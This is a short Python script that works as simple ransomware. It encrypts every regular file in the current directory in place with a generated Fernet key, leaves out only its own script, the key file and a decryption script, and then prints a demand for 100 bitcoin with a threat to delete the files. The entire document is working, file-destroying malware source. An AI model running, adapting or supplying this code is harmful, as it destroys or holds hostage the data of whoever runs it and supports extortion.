import os

from cryptography.fernet import Fernet

# lets find some files
files = []

for file in os.listdir():
    if file == "voldermort.py" or file == "thekey.key" or file == "decryption.py":
        continue

    if os.path.isfile(file):
        files.append(file)


key = Fernet.generate_key()

with open("thekey.key", "wb") as thekey:
    thekey.write(key)

for file in files:
    with open(file, "rb") as thefile:
        contents = thefile.read()
        content_encrypted = Fernet(key).encrypt(contents)
    with open(file, "wb") as thefile:
        thefile.write(content_encrypted)

print("""
ALL OF YOUR  FILES HAVE BEEN ENCRYPTED! SEND ME 100 BITCOIN OR ILL DELETE THEM IN 24 HOURS
""")
